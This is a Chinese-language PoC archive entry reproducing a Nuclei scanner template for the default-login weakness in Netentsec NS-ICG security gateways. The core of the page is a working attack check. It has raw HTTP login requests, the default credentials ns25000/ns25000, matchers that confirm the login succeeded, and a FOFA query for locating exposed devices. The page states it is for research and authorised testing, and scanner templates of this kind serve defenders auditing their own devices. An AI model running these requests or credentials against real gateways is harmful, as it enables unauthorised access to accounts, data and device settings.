---
title: 'nsicg-default-login: Netentsec NS-ICG - Default Login'
cve: ''
severity: 高危
type: ''
vendor: netentsec
product: Netentsec NS-ICG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
biupoc_url: https://poc.biu.life/ti/znql843hzCb7iGDXxsBQfEEGvvizE_PEtM7it3xfGXU7DFPp7f_UcfDy3keUbzBI6bOF2Rv8q-L5kwC11CKiokCqwTw5pJU
references:
- https://pentest-tools.com/vulnerabilities-exploits/netentsec-ns-icg-default-login_25854
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://s4e.io/tools/netentsec-ns-icg-default-login-scanner
- https://www.netentsec.com/en/index.php?m=content&c=index&a=lists&catid=15
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://wk.baidu.com/view/fe497541be1e650e52ea9948
---

# nsicg-default-login: Netentsec NS-ICG - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/znql843hzCb7iGDXxsBQfEEGvvizE_PEtM7it3xfGXU7DFPp7f_UcfDy3keUbzBI6bOF2Rv8q-L5kwC11CKiokCqwTw5pJU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netentsec NS-ICG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Netentsec NS-ICG contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: nsicg-default-login

info:
  name: Netentsec NS-ICG - Default Login
  author: pikpikcu
  severity: high
  description: |
    Netentsec NS-ICG contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2016-08603
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:netentsec:application_security_gateway:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: "NS-ICG"
    product: application_security_gateway
    vendor: netentsec
  tags: nsicg,default-login,vuln

http:
  - raw:
      - |
        @timeout: 25s
        POST /user/login/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        usrname={{username}}&pass={{password}}&signinfo=&ukey_user_flag=0&SlotSerialNumber=&agree=
      - |
        @timeout: 25s
        GET /user/main HTTP/1.1
        Host: {{Hostname}}
        Referer: {{BaseURL}}/user/login/

    attack: pitchfork
    payloads:
      username:
        - ns25000
      password:
        - ns25000
    matchers:
      - type: dsl
        dsl:
          - 'contains(header_1, "/user/main/")'
          - 'status_code_1 == 302'
          - 'status_code_2 == 200'
          - contains(body_2, "var loguser = \'ns25000")
        condition: and
# digest: 4a0a00473045022004ec900432d034ad569c5da76749b5e6d740863985da1549b8208edbdec4b428022100aaf9d7b159fa9236d2586a878b407e884ce66de48132be5d960fafcd9f0ed843:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nsicg-default-login-netentsec-ns-icg-default-login.yaml`](../../pocs/2025/2025_nsicg-default-login-netentsec-ns-icg-default-login.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/netentsec-ns-icg-default-login_25854
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://s4e.io/tools/netentsec-ns-icg-default-login-scanner
- https://www.netentsec.com/en/index.php?m=content&c=index&a=lists&catid=15
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://wk.baidu.com/view/fe497541be1e650e52ea9948
